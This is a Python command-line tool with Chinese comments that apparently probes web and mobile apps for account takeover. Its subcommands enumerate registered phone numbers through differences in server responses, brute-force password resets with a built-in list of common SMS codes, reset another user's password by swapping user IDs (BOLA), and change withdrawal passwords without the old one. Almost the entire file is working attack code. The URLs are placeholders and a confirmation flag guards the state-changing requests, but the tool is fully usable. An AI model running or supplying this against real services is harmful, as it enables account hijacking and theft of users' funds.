#!/usr/bin/env python3
"""ATO / 重置 / 提现密码探针 — 四子命令，各自独立。

纯 stdlib。dummy-reset / bola-reset / withdraw-pwd 会改目标状态，必须显式 --yes；
不加 --yes 只打印将要发的请求（干跑）。

用法:
  # ① 存在性神谕：同一手机号打注册/登录/找回，看回显差异
  python3 tools/ops/ato_reset_withdraw_probe.py oracle \
      --register-url 'https://授权/api/reg/sendSms' --login-url 'https://授权/api/login' \
      --reset-url 'https://授权/api/reset/sendSms' --phone 13800138000 --dry-run

  # ② 假重置：固定验证码试万能码
  python3 tools/ops/ato_reset_withdraw_probe.py dummy-reset \
      --url 'https://授权/api/reset/doReset' --phone 13800138000 --new-pass 'Abc12345' --yes

  # ③ BOLA 重置：本人 token + 改 userName 到别人
  python3 tools/ops/ato_reset_withdraw_probe.py bola-reset \
      --url 'https://授权/api/user/resetPassword' --token '<本人JWT>' \
      --self-id 10086 --target-id 10001 --new-pass 'Abc12345' --yes

  # ④ 提现密码：无旧密码直接设新
  python3 tools/ops/ato_reset_withdraw_probe.py withdraw-pwd \
      --url 'https://授权/api/wallet/setPayPwd' --token '<本人JWT>' --new-pwd '123456' --yes
"""
from __future__ import annotations

import argparse
import json
import os
import time
import urllib.error
import urllib.request

UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

MAGIC_CODES = ['000000', '111111', '123456', '888888', '666666', '999999',
               '1234', '0000', '1111', '654321', '112233', '00000']


def post_json(url: str, payload: dict, headers: dict | None = None, timeout: float = 10.0) -> tuple[int, str]:
    data = json.dumps(payload).encode()
    h = {'User-Agent': UA, 'Content-Type': 'application/json', 'Accept': 'application/json'}
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, data=data, headers=h, method='POST')
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(65536).decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, (e.read(65536).decode('utf-8', 'replace') if e.fp else '')
    except Exception as e:  # noqa: BLE001
        return 0, str(e)[:300]


def get_json(url: str, headers: dict | None = None, timeout: float = 10.0) -> tuple[int, str]:
    h = {'User-Agent': UA, 'Accept': 'application/json'}
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(65536).decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, (e.read(65536).decode('utf-8', 'replace') if e.fp else '')
    except Exception as e:  # noqa: BLE001
        return 0, str(e)[:300]


def write_case(case_dir: str, row: dict) -> None:
    os.makedirs(case_dir, exist_ok=True)
    with open(os.path.join(case_dir, 'ledger.jsonl'), 'a', encoding='utf-8') as f:
        f.write(json.dumps({'type': 'evidence', 'ts': int(time.time()), **row}, ensure_ascii=False) + '\n')


def auth(token: str) -> dict:
    return {'Authorization': 'Bearer ' + token} if token else {}


# ── ① oracle ────────────────────────────────────────────────────────────────
def cmd_oracle(a) -> int:
    print('[ato] oracle  phone=%s  %s' % (a.phone, '*** DRY-RUN ***' if a.dry_run else ''))
    probes = [
        ('register', a.register_url, {'phone': a.phone, 'mobile': a.phone}),
        ('login', a.login_url, {'phone': a.phone, 'password': 'Zz_%d' % int(time.time())}),
        ('reset', a.reset_url, {'phone': a.phone, 'mobile': a.phone}),
    ]
    results = []
    for name, url, payload in probes:
        if not url:
            continue
        if a.dry_run:
            print('  [dry] %-9s POST %s  %s' % (name, url, json.dumps(payload, ensure_ascii=False)))
            continue
        code, body = post_json(url, payload, timeout=a.timeout)
        print('  %-9s %3d  %s' % (name, code, body[:200].replace('\n', ' ')))
        results.append({'probe': name, 'status': code, 'body': body[:500]})

    if a.dry_run or not results:
        return 0

    # 判定：同一手机号，多个入口回显不一致 → 存在性可测
    bodies = [r['body'] for r in results]
    keys = set()
    for b in bodies:
        for k in ('已注册', '未注册', '不存在', '已存在', '用户不存在', '该手机号', 'not found', 'exists'):
            if k in b:
                keys.add(k)
    print()
    if len(set(bodies)) > 1:
        print('[ato] *** 存在性神谕成立：不同入口回显不一致 → 可按差异批量判定手机号注册态')
        if keys:
            print('[ato] 差异词: %s' % ', '.join(sorted(keys)))
    else:
        print('[ato] 回显一致 → 需换参数名或换入口再测')
    if a.case:
        for r in results:
            write_case(a.case, {'kind': 'ato_oracle', 'phone': a.phone, **r})
    return 0


# ── ② dummy-reset ───────────────────────────────────────────────────────────
def cmd_dummy_reset(a) -> int:
    print('[ato] dummy-reset  url=%s  phone=%s  %s' % (
        a.url, a.phone, '*** DRY-RUN ***' if a.dry_run else ''))
    codes = a.code.split(',') if a.code else MAGIC_CODES
    if not a.yes:
        print('  [gate] 未加 --yes → 只打印，不发请求')
        for c in codes[:4]:
            payload = {'phone': a.phone, 'mobile': a.phone, 'code': c,
                       'smsCode': c, 'verifyCode': c, 'password': a.new_pass,
                       'newPassword': a.new_pass}
            print('  [dry] code=%-6s POST %s' % (c, a.url))
        print('  [dry] 共 %d 个码' % len(codes))
        return 0

    for c in codes:
        payload = {'phone': a.phone, 'mobile': a.phone, 'code': c,
                   'smsCode': c, 'verifyCode': c, 'password': a.new_pass,
                   'newPassword': a.new_pass}
        code, body = post_json(a.url, payload, timeout=a.timeout)
        ok = code in (200, 201) and not any(x in body for x in ('错误', '失败', 'invalid', 'error', 'false'))
        tag = '*** 通过 ***' if ok else ''
        print('  code=%-6s → %3d  %-50s %s' % (c, code, body[:50].replace('\n', ' '), tag))
        if a.case:
            write_case(a.case, {'kind': 'ato_dummy_reset', 'phone': a.phone, 'code': c,
                                'status': code, 'accepted': ok, 'url': a.url})
        if ok:
            print('[ato] 万能码 %r 生效 → 任意账号可重置' % c)
            return 0
    print('[ato] 试完 %d 个码，全未通过' % len(codes))
    return 1


# ── ③ bola-reset ────────────────────────────────────────────────────────────
def cmd_bola_reset(a) -> int:
    print('[ato] bola-reset  url=%s  self=%s → target=%s  %s' % (
        a.url, a.self_id, a.target_id, '*** DRY-RUN ***' if a.dry_run else ''))
    payload = {'userId': a.target_id, 'id': a.target_id, 'uid': a.target_id,
               'userName': a.target_id, 'username': a.target_id,
               'password': a.new_pass, 'newPassword': a.new_pass}
    if not a.yes:
        print('  [gate] 未加 --yes → 只打印')
        print('  [dry] POST %s' % a.url)
        print('  [dry] Authorization: Bearer <本人token>')
        print('  [dry] %s' % json.dumps(payload, ensure_ascii=False))
        print('  [dry] 判定: 目标账号用新密码能否登录（另跑 --verify-url）')
        return 0

    code, body = post_json(a.url, payload, auth(a.token), a.timeout)
    ok = code in (200, 201) and not any(x in body for x in ('无权限', '越权', 'forbidden', '403'))
    print('  → %3d  %s' % (code, body[:300].replace('\n', ' ')))
    print('[ato] %s' % ('*** BOLA 成立：改了非本人 userId ***' if ok else '被拒/无变化'))
    if a.case:
        write_case(a.case, {'kind': 'ato_bola_reset', 'url': a.url, 'self': a.self_id,
                            'target': a.target_id, 'status': code, 'accepted': ok,
                            'payload': payload})
    return 0 if ok else 1


# ── ④ withdraw-pwd ──────────────────────────────────────────────────────────
def cmd_withdraw_pwd(a) -> int:
    print('[ato] withdraw-pwd  url=%s  %s' % (a.url, '*** DRY-RUN ***' if a.dry_run else ''))
    payload = {'payPwd': a.new_pwd, 'withdrawPwd': a.new_pwd, 'tradePwd': a.new_pwd,
               'password': a.new_pwd, 'newPayPwd': a.new_pwd}
    if a.old_pwd:
        payload['oldPayPwd'] = a.old_pwd
    if not a.yes:
        print('  [gate] 未加 --yes → 只打印')
        print('  [dry] POST %s' % a.url)
        print('  [dry] %s' % json.dumps(payload, ensure_ascii=False))
        print('  [dry] 关键点: 不带 oldPayPwd，看是否仍成功（无旧密码校验）')
        return 0

    code, body = post_json(a.url, payload, auth(a.token), a.timeout)
    ok = code in (200, 201) and not any(x in body for x in ('错误', '失败', 'invalid', 'error', '需要旧'))
    print('  → %3d  %s' % (code, body[:300].replace('\n', ' ')))
    print('[ato] %s' % ('*** 提现密码可无旧密码直接改 ***' if ok else '被拒'))
    if a.case:
        write_case(a.case, {'kind': 'ato_withdraw_pwd', 'url': a.url, 'status': code,
                            'accepted': ok, 'had_old': bool(a.old_pwd), 'payload': payload})
    return 0 if ok else 1


def main() -> int:
    ap = argparse.ArgumentParser(description='ATO / 重置 / 提现密码探针')
    sub = ap.add_subparsers(dest='cmd', required=True)

    def common(p):
        p.add_argument('--timeout', type=float, default=10.0)
        p.add_argument('--case', help='案卷目录')
        p.add_argument('--dry-run', action='store_true')

    p = sub.add_parser('oracle', help='存在性神谕')
    p.add_argument('--register-url')
    p.add_argument('--login-url')
    p.add_argument('--reset-url')
    p.add_argument('--phone', required=True)
    common(p)
    p.set_defaults(func=cmd_oracle)

    p = sub.add_parser('dummy-reset', help='固定验证码重置')
    p.add_argument('--url', required=True)
    p.add_argument('--phone', required=True)
    p.add_argument('--new-pass', default='Abc12345!')
    p.add_argument('--code', help='逗号分隔，默认内置 %d 个' % len(MAGIC_CODES))
    p.add_argument('--yes', action='store_true', help='确认要发会改状态的请求')
    common(p)
    p.set_defaults(func=cmd_dummy_reset)

    p = sub.add_parser('bola-reset', help='越权改别人密码')
    p.add_argument('--url', required=True)
    p.add_argument('--token', default='', help='本人 JWT')
    p.add_argument('--self-id', default='')
    p.add_argument('--target-id', required=True)
    p.add_argument('--new-pass', default='Abc12345!')
    p.add_argument('--yes', action='store_true')
    common(p)
    p.set_defaults(func=cmd_bola_reset)

    p = sub.add_parser('withdraw-pwd', help='提现密码无旧密码改')
    p.add_argument('--url', required=True)
    p.add_argument('--token', default='')
    p.add_argument('--old-pwd')
    p.add_argument('--new-pwd', default='123456')
    p.add_argument('--yes', action='store_true')
    common(p)
    p.set_defaults(func=cmd_withdraw_pwd)

    a = ap.parse_args()
    return a.func(a)


if __name__ == '__main__':
    raise SystemExit(main())
